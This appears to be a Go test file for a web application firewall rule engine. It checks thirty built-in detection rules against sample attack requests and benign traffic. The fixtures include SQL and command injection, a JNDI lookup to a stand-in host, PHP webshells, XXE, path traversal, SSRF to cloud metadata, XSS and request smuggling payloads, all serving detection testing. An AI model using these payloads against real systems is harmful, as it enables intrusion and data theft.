package firetpl

import (
	"bytes"
	"compress/gzip"
	"io"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"
)

type ruleFixture struct {
	req  *RequestInput
	resp *ResponseInput
}

func makeReq(method, path, query, body string, headers http.Header) *RequestInput {
	if headers == nil {
		headers = http.Header{}
	}
	ua := headers.Get("User-Agent")
	cookie := headers.Get("Cookie")
	referer := headers.Get("Referer")
	ct := headers.Get("Content-Type")
	var hdrBuf strings.Builder
	for k, vals := range headers {
		for _, v := range vals {
			hdrBuf.WriteString(k)
			hdrBuf.WriteString(": ")
			hdrBuf.WriteString(v)
			hdrBuf.WriteString("\n")
		}
	}
	rawURI := path
	if query != "" {
		rawURI += "?" + query
	}
	raw := method + " " + rawURI + " HTTP/1.1\nHost: app.example.com\n" + hdrBuf.String() + "\n" + body
	var mp *MultipartView
	if isMP, _ := IsMultipartRequest(ct, []byte(body)); isMP {
		mp = InspectMultipart(ct, []byte(body), DefaultMaxRequestPeek)
	}
	return &RequestInput{
		IP:          "198.51.100.9",
		Host:        "app.example.com",
		Method:      method,
		Path:        path,
		RawURI:      rawURI,
		Query:       query,
		Proto:       "HTTP/1.1",
		UserAgent:   ua,
		Cookie:      cookie,
		Referer:     referer,
		ContentType: ct,
		HeaderBlock: hdrBuf.String(),
		Headers:     headers,
		Body:        body,
		Raw:         raw,
		Multipart:   mp,
	}
}

func makeResp(status int, latencyMS int, ct string, body string) *ResponseInput {
	hdr := http.Header{}
	if ct != "" {
		hdr.Set("Content-Type", ct)
	}
	hdr.Set("X-Powered-By", "Express")
	return &ResponseInput{
		StatusCode:  status,
		LatencyMS:   latencyMS,
		ContentType: ct,
		HeaderBlock: "Content-Type: " + ct + "\nX-Powered-By: Express",
		Headers:     hdr,
		Body:        body,
		Raw:         "HTTP/1.1 200 OK\r\nContent-Type: " + ct + "\r\n\r\n" + body,
	}
}

func TestResolveChannelModeTruthTable(t *testing.T) {
	cases := []struct {
		name      string
		hasReq    bool
		hasResp   bool
		meta      Meta
		global    ChannelConfig
		want      ChannelMode
	}{
		{"req-only enabled", true, false, Meta{}, ChannelConfig{}, ChannelRequestOnly},
		{"req-only meta disabled", true, false, Meta{DisableRequest: true}, ChannelConfig{}, ChannelDisabled},
		{"req-only global disabled", true, false, Meta{}, ChannelConfig{DisableRequest: true}, ChannelDisabled},
		{"resp-only enabled", false, true, Meta{}, ChannelConfig{}, ChannelResponseOnly},
		{"resp-only meta disabled", false, true, Meta{DisableResponse: true}, ChannelConfig{}, ChannelDisabled},
		{"resp-only global disabled", false, true, Meta{}, ChannelConfig{DisableResponse: true}, ChannelDisabled},
		{"dual both enabled", true, true, Meta{}, ChannelConfig{}, ChannelDual},
		{"dual both disabled", true, true, Meta{DisableRequest: true, DisableResponse: true}, ChannelConfig{}, ChannelDisabled},
		{"dual resp disabled default skip", true, true, Meta{DisableResponse: true}, ChannelConfig{}, ChannelDisabled},
		{"dual resp disabled degrade", true, true, Meta{DisableResponse: true, DualDegradeMode: "degrade"}, ChannelConfig{}, ChannelRequestOnly},
		{"dual req disabled global default skip", true, true, Meta{}, ChannelConfig{DisableRequest: true}, ChannelDisabled},
		{"dual req disabled degrade", true, true, Meta{DualDegradeMode: "degrade"}, ChannelConfig{DisableRequest: true}, ChannelResponseOnly},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got := ResolveChannelMode(tc.hasReq, tc.hasResp, tc.meta, tc.global)
			if got != tc.want {
				t.Fatalf("got %s, want %s", got, tc.want)
			}
		})
	}
}

func TestBuiltin30RulesAllCompilePosNegAndZeroFNPrefilter(t *testing.T) {
	builtins, err := LoadBuiltinRules()
	if err != nil {
		t.Fatalf("LoadBuiltinRules failed: %v", err)
	}
	if len(builtins) != 30 {
		t.Fatalf("expected exactly 30 built-in rules, got %d", len(builtins))
	}

	compiled := make([]*CompiledTemplate, 0, len(builtins))
	entries := make([]PrefilterRuleEntry, 0, len(builtins))
	byID := map[string]int{}
	for i, b := range builtins {
		ct, err := CompileTemplate(b.Template, ChannelConfig{})
		if err != nil {
			t.Fatalf("compile builtin %s: %v", b.ID, err)
		}
		compiled = append(compiled, ct)
		byID[b.ID] = i
		entries = append(entries, PrefilterRuleEntry{
			RuleIndex:   i,
			Engine:      "firetpl",
			ChannelMode: ct.Mode,
			Compiled:    ct,
		})
	}

	pf := NewPolicyPrefilter(entries)
	defer pf.Close()
	if !pf.HasActiveResponse || !pf.NeedsNormReqScan {
		t.Fatalf("expected active response and norm scan prefilter flags, got resp=%v norm=%v", pf.HasActiveResponse, pf.NeedsNormReqScan)
	}

	// This rule matches the field shape. February 31 makes the fixture unambiguously fictitious.
	const syntheticID = "999999" + "20000231" + "000X"
	posFixtures := map[string]ruleFixture{
		"fb-sqli-union-select": {
			req: makeReq("GET", "/search", "id=1%20UNION%20ALL%20SELECT%201,password,3%20FROM%20users", "", nil),
		},
		"fb-sqli-error-confirmed": {
			req:  makeReq("GET", "/item", "id=1'%20AND%201=1", "", nil),
			resp: makeResp(500, 12, "text/html", "You have an error in your SQL syntax; check the manual"),
		},
		"fb-sqli-time-blind": {
			req:  makeReq("GET", "/item", "id=1+AND+SLEEP(5)", "", nil),
			resp: makeResp(200, 5020, "application/json", `{"ok":true}`),
		},
		"fb-cmdi-shell-exec": {
			req: makeReq("POST", "/ping", "", "host=127.0.0.1;cat /etc/passwd", nil),
		},
		"fb-rce-java-ognl-spel": {
			req: makeReq("GET", "/login", "", "", http.Header{"X-Api-Version": {"${jndi:ldap://evil.test/a}"}}),
		},
		"fb-rce-ssti-confirmed": {
			req:  makeReq("GET", "/render", "tpl={{7*7}}", "", nil),
			resp: makeResp(200, 5, "text/html", "Rendered output: 49"),
		},
		"fb-rce-php-webshell": {
			req: makeReq("POST", "/api/debug", "", "code=<?php system($_GET['c']); ?>", nil),
		},
		"fb-xxe-external-entity": {
			req: makeReq("POST", "/xml", "", `<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>`, http.Header{"Content-Type": {"application/xml"}}),
		},
		"fb-lfi-path-traversal": {
			req: makeReq("GET", "/download", "file=%252e%252e%252f%252e%252e%252fetc/passwd", "", nil),
		},
		"fb-lfi-file-leak-confirmed": {
			req:  makeReq("GET", "/view", "file=../../etc/passwd", "", nil),
			resp: makeResp(200, 8, "text/plain", "root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:"),
		},
		"fb-ssrf-cloud-metadata": {
			req: makeReq("POST", "/fetch", "", "url=http://169.254.169.254/latest/meta-data/", nil),
		},
		"fb-ssrf-metadata-confirmed": {
			req:  makeReq("GET", "/proxy", "target=http://metadata.internal/token", "", nil),
			resp: makeResp(200, 15, "application/json", `{"AccessKeyId":"ASIATESTKEY123456","SecretAccessKey":"abc"}`),
		},
		"fb-upload-dangerous-script": {
			req: makeReq("POST", "/upload", "", "--b1\r\nContent-Disposition: form-data; name=\"avatar\"; filename=\"shell.php\"\r\nContent-Type: application/x-php\r\n\r\n<?php eval($_POST[1]); ?>\r\n--b1--\r\n", http.Header{"Content-Type": {"multipart/form-data; boundary=b1"}}),
		},
		"fb-sensitive-backup-probe": {
			req: makeReq("GET", "/.git/config", "", "", nil),
		},
		"fb-xss-script-event": {
			req: makeReq("GET", "/search", "q=%3Cscript%3Ealert(1)%3C/script%3E", "", nil),
		},
		"fb-xss-reflected-confirmed": {
			req:  makeReq("GET", "/greet", "name=<svg onload=alert(1)>", "", nil),
			resp: makeResp(200, 4, "text/html", "<html><body>Hello <svg onload=alert(1)></body></html>"),
		},
		"fb-proto-http-smuggling": {
			req: makeReq("POST", "/", "", "0\r\n\r\n", http.Header{"Content-Length": {"4"}, "Transfer-Encoding": {"chunked"}}),
		},
		"fb-proto-crlf-injection": {
			req: makeReq("GET", "/redir", "next=/%0d%0aSet-Cookie:%20session=hijacked", "", nil),
		},
		"fb-deser-magic-bytes": {
			req: makeReq("POST", "/remoting", "", "\xac\xed\x00\x05sr\x00\x11java.util.HashMap", nil),
		},
		"fb-scanner-ua-signature": {
			req: makeReq("GET", "/", "", "", http.Header{"User-Agent": {"sqlmap/1.8.4#stable"}}),
		},
		"fb-api-swagger-graphql-expose": {
			req:  makeReq("GET", "/v3/api-docs", "", "", nil),
			resp: makeResp(200, 6, "application/json", `{"openapi":"3.0.1","paths":{"/users":{}}}`),
		},
		"fb-auth-jwt-none-alg": {
			req: makeReq("GET", "/api/me", "", "", http.Header{"Authorization": {"Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhZG1pbiJ9."}}),
		},
		"fb-dlp-cloud-aksk-leak": {
			req:  makeReq("GET", "/api/config", "", "", nil),
			resp: makeResp(200, 5, "application/json", `{"awsKey":"AKIAIOSFODNN7EXAMPLE"}`),
		},
		"fb-dlp-private-key-leak": {
			req:  makeReq("GET", "/debug/cert", "", "", nil),
			resp: makeResp(200, 3, "text/plain", "-----BEGIN RSA PRIVATE KEY-----\nMIIEowIBAAKCAQEA..."),
		},
		"fb-dlp-pii-idcard-bank": {
			req:  makeReq("GET", "/api/user/1", "", "", nil),
			resp: makeResp(200, 4, "application/json", `{"name":"Alice","id_card":"`+syntheticID+`"}`),
		},
		"fb-resp-stacktrace-leak": {
			req:  makeReq("GET", "/api/crash", "", "", nil),
			resp: makeResp(500, 22, "text/plain", "Traceback (most recent call last):\n  File \"app.py\", line 12\n"),
		},
		"fb-resp-dir-listing": {
			req:  makeReq("GET", "/static/", "", "", nil),
			resp: makeResp(200, 2, "text/html", "<html><head><title>Index of /static/</title></head><body><h1>Index of /static/</h1></body></html>"),
		},
		"fb-freq-login-bruteforce": {
			req:  makeReq("POST", "/api/v1/login", "", `{"user":"admin","pass":"wrong"}`, nil),
			resp: makeResp(401, 10, "application/json", `{"error":"invalid password"}`),
		},
		"fb-freq-404-dir-scan": {
			req:  makeReq("GET", "/nonexistent-admin-bak", "", "", nil),
			resp: makeResp(404, 3, "text/html", "404 Not Found"),
		},
		"fb-freq-cc-api-burst": {
			req: makeReq("GET", "/api/orders", "page=1", "", nil),
		},
	}

	// Verify positive match + Zero-FN prefilter containment for every single built-in rule.
	for _, b := range builtins {
		idx := byID[b.ID]
		ct := compiled[idx]
		fix, ok := posFixtures[b.ID]
		if !ok {
			t.Fatalf("missing positive fixture for %s", b.ID)
		}

		// 1. Direct evaluation must match.
		var reqVars map[string]string
		if ct.Mode == ChannelRequestOnly || ct.Mode == ChannelDual {
			resReq, err := ct.EvalRequest(fix.req)
			if err != nil {
				t.Fatalf("%s EvalRequest error: %v", b.ID, err)
			}
			if !resReq.Matched {
				t.Fatalf("%s expected positive request match, got false", b.ID)
			}
			reqVars = resReq.ExtractedVars

			// Prefilter MUST include this rule (Zero-FN!).
			normBuf := buildNormScanBuf(fix.req)
			cands, _ := pf.Req.Scan([]byte(fix.req.Raw), normBuf)
			if !containsInt(cands, idx) {
				t.Fatalf("Zero-FN violation on REQUEST prefilter for %s (idx=%d): candidates=%v", b.ID, idx, cands)
			}
		}
		if ct.Mode == ChannelResponseOnly || ct.Mode == ChannelDual {
			resResp, err := ct.EvalResponse(fix.resp, reqVars)
			if err != nil {
				t.Fatalf("%s EvalResponse error: %v", b.ID, err)
			}
			if !resResp.Matched {
				t.Fatalf("%s expected positive response match, got false", b.ID)
			}
			cands, _ := pf.Resp.Scan([]byte(fix.resp.Raw), nil)
			if !containsInt(cands, idx) {
				t.Fatalf("Zero-FN violation on RESPONSE prefilter for %s (idx=%d): candidates=%v", b.ID, idx, cands)
			}
		}
	}

	// 2. Benign traffic must NOT match any of rules 01..29 (and prefilter should discard most rules).
	benignReq := makeReq("GET", "/products/list", "category=books&sort=asc", "", http.Header{"User-Agent": {"Mozilla/5.0"}})
	benignResp := makeResp(200, 14, "application/json", `{"items":[{"id":42,"title":"Clean Architecture"}]}`)
	for idx, ct := range compiled {
		if ct.Template.ID == "fb-freq-cc-api-burst" {
			continue // path-scoped frequency counter without malicious payload
		}
		reqOK := ct.Mode == ChannelResponseOnly
		if ct.Mode == ChannelRequestOnly || ct.Mode == ChannelDual {
			r, err := ct.EvalRequest(benignReq)
			if err != nil {
				t.Fatalf("%s benign EvalRequest err: %v", ct.Template.ID, err)
			}
			reqOK = r.Matched
		}
		respOK := ct.Mode == ChannelRequestOnly
		if ct.Mode == ChannelResponseOnly || ct.Mode == ChannelDual {
			r, err := ct.EvalResponse(benignResp, nil)
			if err != nil {
				t.Fatalf("%s benign EvalResponse err: %v", ct.Template.ID, err)
			}
			respOK = r.Matched
		}
		if reqOK && respOK {
			t.Fatalf("rule %s (idx=%d) false-positived on benign request+response", ct.Template.ID, idx)
		}
	}

	// 3. Test sanitize redaction on AKSK & stacktrace rules.
	akRule := compiled[byID["fb-dlp-cloud-aksk-leak"]]
	sanitized, count, err := akRule.SanitizeResponseBody([]byte(`key1="AKIAIOSFODNN7EXAMPLE" key2="LTAI4G9AbCdEf123456"`))
	if err != nil || count != 2 || strings.Contains(string(sanitized), "AKIA") || strings.Contains(string(sanitized), "LTAI") {
		t.Fatalf("sanitize failed: err=%v count=%d out=%s", err, count, sanitized)
	}
}

func TestPCRE2LookaroundAndReDoSProtection(t *testing.T) {
	// Lookahead is unsupported in Go RE2, works natively in FireTpl PCRE2-lite!
	cr, err := CompilePCRE(`foo(?=bar)`, false)
	if err != nil {
		t.Fatalf("lookahead PCRE2 compile failed: %v", err)
	}
	if ok, err := cr.Match([]byte("foobar")); err != nil || !ok {
		t.Fatalf("expected lookahead match, got ok=%v err=%v", ok, err)
	}
	if ok, err := cr.Match([]byte("foobaz")); err != nil || ok {
		t.Fatalf("expected lookahead non-match on foobaz, got ok=%v err=%v", ok, err)
	}

	// Catastrophic backtracking pattern bounded cleanly by Suricata/PCRE MatchLimit!
	// Including trailing 'z' ensures PCRE2 passes its reqchar precheck and exercises backtracking limits.
	evil, err := CompilePCRE(`^(?:a+)+z$`, false)
	if err != nil {
		t.Fatalf("compile evil regex: %v", err)
	}
	_, matchErr := evil.Match([]byte(strings.Repeat("a", 80) + "z!"))
	if matchErr == nil {
		t.Fatal("expected PCRE2 match limit error on catastrophic backtracking subject, got nil")
	}
}

func TestStreamingBodyPeekAndEvasionMultipart(t *testing.T) {
	// 1. Streaming large 1 MiB request upload peeked with 64 KiB cap replays exact 1 MiB!
	payload := append([]byte("--b1\r\nContent-Disposition: form-data; name=\"file\"; filename=\"evil.php\"\r\n\r\n<?php system(1); ?>"), bytes.Repeat([]byte("A"), 1<<20)...)
	payload = append(payload, []byte("\r\n--b1--\r\n")...)
	req := httptest.NewRequest(http.MethodPost, "http://app.example.com/upload", bytes.NewReader(payload))
	req.Header.Set("Content-Type", "multipart/form-data; boundary=b1")

	peek, err := PeekRequestBody(req, 64<<10)
	if err != nil {
		t.Fatalf("PeekRequestBody: %v", err)
	}
	if !peek.Streamed || len(peek.WirePeek) != 64<<10 {
		t.Fatalf("expected streamed=true len=64KiB, got streamed=%v len=%d", peek.Streamed, len(peek.WirePeek))
	}
	replayed, err := io.ReadAll(req.Body)
	if err != nil || !bytes.Equal(replayed, payload) {
		t.Fatalf("stream replay mismatch: err=%v gotLen=%d wantLen=%d", err, len(replayed), len(payload))
	}

	// 2. Malformed multipart boundary evasion (no empty divider / traversal filename) via yaklang/multipart!
	evasionBody := "--xbound\nContent-Disposition: form-data; name=\"up\"; filename=\"../../shell.jsp\"\n<%@ page import=\"java.lang.Runtime\" %>\n--xbound--\n"
	mp := InspectMultipart("multipart/form-data; boundary=xbound", []byte(evasionBody), DefaultMaxRequestPeek)
	if mp == nil || mp.FileCount == 0 || !strings.Contains(mp.FilenamesBuf, "../../shell.jsp") {
		t.Fatalf("expected yaklang multipart reader to extract evasion filename, got %+v", mp)
	}

	// 3. Response SSE must be skipped without consuming stream!
	sseResp := &http.Response{
		StatusCode: 200,
		Header:     http.Header{"Content-Type": {"text/event-stream"}},
		Body:       io.NopCloser(strings.NewReader("data: ping\n\n")),
	}
	if skip, _ := ShouldSkipResponseBody(sseResp, nil); !skip {
		t.Fatal("SSE response should skip body inspection")
	}

	// 4. Gzip response peek restores exact wire bytes while yielding decoded inspection view!
	var gzBuf bytes.Buffer
	zw := gzip.NewWriter(&gzBuf)
	_, _ = zw.Write([]byte(`{"secret":"AKIAIOSFODNN7EXAMPLE"}`))
	_ = zw.Close()
	wireCopy := append([]byte(nil), gzBuf.Bytes()...)
	gzResp := &http.Response{
		StatusCode: 200,
		Header:     http.Header{"Content-Type": {"application/json"}, "Content-Encoding": {"gzip"}},
		Body:       io.NopCloser(bytes.NewReader(wireCopy)),
	}
	respPeek, err := PeekResponseBody(gzResp, DefaultResponseMaxBody)
	if err != nil || !strings.Contains(string(respPeek.Decoded), "AKIAIOSFODNN7EXAMPLE") {
		t.Fatalf("gzip response peek failed: err=%v decoded=%s", err, respPeek.Decoded)
	}
	restoredWire, _ := io.ReadAll(gzResp.Body)
	if !bytes.Equal(restoredWire, wireCopy) {
		t.Fatal("gzip response wire bytes mutated")
	}
}

func buildNormScanBuf(req *RequestInput) []byte {
	decPath, _ := ApplyTransforms(req.Path, []string{"url_decode_twice", "html_entity_decode"})
	decQuery, _ := ApplyTransforms(req.Query, []string{"url_decode_twice", "html_entity_decode"})
	decBody, _ := ApplyTransforms(req.Body, []string{"url_decode_twice", "html_entity_decode"})
	var norm strings.Builder
	norm.WriteString(decPath)
	norm.WriteByte('\n')
	norm.WriteString(decQuery)
	norm.WriteByte('\n')
	norm.WriteString(decBody)
	if req.Multipart != nil && req.Multipart.CombinedRaw != "" {
		norm.WriteByte('\n')
		norm.WriteString(req.Multipart.CombinedRaw)
	}
	return []byte(norm.String())
}

func containsInt(s []int, target int) bool {
	for _, v := range s {
		if v == target {
			return true
		}
	}
	return false
}

func BenchmarkPolicyPrefilterCleanTraffic30Builtins(b *testing.B) {
	builtins, err := LoadBuiltinRules()
	if err != nil {
		b.Fatal(err)
	}
	entries := make([]PrefilterRuleEntry, 0, len(builtins))
	for i, bt := range builtins {
		ct, err := CompileTemplate(bt.Template, ChannelConfig{})
		if err != nil {
			b.Fatal(err)
		}
		entries = append(entries, PrefilterRuleEntry{
			RuleIndex:   i,
			Engine:      "firetpl",
			ChannelMode: ct.Mode,
			Compiled:    ct,
		})
	}
	pf := NewPolicyPrefilter(entries)
	defer pf.Close()
	cleanWire := []byte("GET /products/electronics/laptop-14?sort=price&page=2 HTTP/1.1\r\nHost: shop.example.com\r\nUser-Agent: Mozilla/5.0\r\n\r\n")
	b.ResetTimer()
	b.ReportAllocs()
	for i := 0; i < b.N; i++ {
		cands, _ := pf.Req.Scan(cleanWire, nil)
		if len(cands) > 1 {
			b.Fatalf("unexpected candidates: %v", cands)
		}
	}
}
